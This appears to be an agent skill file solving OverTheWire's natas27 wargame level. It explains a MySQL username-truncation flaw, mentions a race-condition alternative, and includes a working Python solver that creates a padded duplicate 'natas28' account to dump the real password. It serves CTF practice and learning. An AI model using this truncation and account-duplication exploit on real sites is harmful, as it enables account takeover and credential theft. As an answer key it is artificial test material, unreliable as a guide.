---
name: natas-27
description: Use when solving OverTheWire natas27: given natas27 credentials, exploit the MySQL truncation bug — create a second "natas28" account by padding the username past the 64-char column limit, then log in with the padded name so dumpData returns the original natas28 row and prints its password.
---

# natas27

## Weakness
The login logic is: if `validUser(username)` and `checkCredentials(username,password)`
then `dumpData(username)`, otherwise `createUser(username,password)`. The `users.username`
column is `varchar(64)`. `createUser()` rejects leading/trailing whitespace (an `$usr != trim($usr)`
check) but then stores `substr($usr,0,64)`, and `dumpData()` selects `where username=trim($usr)`
and returns the **first** matching row.

MySQL truncation: submit `"natas28" + 57 spaces + "a"` (65 chars). The trailing `a`
survives the `trim` check, then `substr(0,64)` drops it, storing exactly `"natas28"` +
57 spaces — a **second** natas28 account with a password we chose. Logging in with that
exact 64-char padded username matches our row in `validUser`/`checkCredentials`, and
`dumpData` trims the name back to `"natas28"` and returns the **original** natas28 row,
printing its real password.

Alternative (race): the target `natas28` row is wiped and re-inserted every ~5 minutes, and `createUser()` does not check for an existing row. Flooding `createUser` requests for a bogus `natas28` account right at the re-population moment can also yield a duplicate row whose password you control. Truncation is deterministic and preferred.

## Solve
Run the solver with the natas27 password:

```
python3 solve.py <natas27_password>
```

It:
1. POSTs `username="natas28"+57 spaces+"a"`, `password=solve27pw` to create the truncated duplicate.
2. POSTs `username="natas28"+57 spaces` (the exact stored value), `password=solve27pw`; the dump shows the original natas28 row, and it prints that `[password]` value.

`solve.py`:

```python
#!/usr/bin/env python3
import sys, re, urllib.request, urllib.parse, base64

PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas27_password>")
URL  = 'http://natas27.natas.labs.overthewire.org/index.php'
AUTH = base64.b64encode(f'natas27:{PW}'.encode()).decode()
MYPASS  = 'solve27pw'
PADDED  = 'natas28' + ' ' * 57            # exactly 64 chars (what gets stored)

def post(username, password):
    data = urllib.parse.urlencode({'username': username, 'password': password}).encode()
    r = urllib.request.Request(URL, data=data)
    r.add_header('Authorization', 'Basic ' + AUTH)
    for _ in range(4):
        try:
            return urllib.request.urlopen(r, timeout=15).read().decode(errors='replace')
        except Exception:
            pass
    return ''

post(PADDED + 'a', MYPASS)                 # 1) create the truncated duplicate
body = post(PADDED, MYPASS)                # 2) log in with the exact padded name

m = re.search(r'\[password\]\s*=&gt;\s*([^\s<]+)', body) or re.search(r'\[password\]\s*=>\s*([^\s<]+)', body)
pw = m.group(1) if m else None
print(pw if pw and pw != MYPASS else 'NOT FOUND (got: %r)' % pw)
```

## Notes
- Must run from a host that can reach `*.natas.labs.overthewire.org` (the user's desktop x1c, not the box).
- The natas27 DB is wiped every 5 minutes, but the original natas28 row is always repopulated, so the attack is repeatable.
- Derives the password live; nothing is hardcoded.
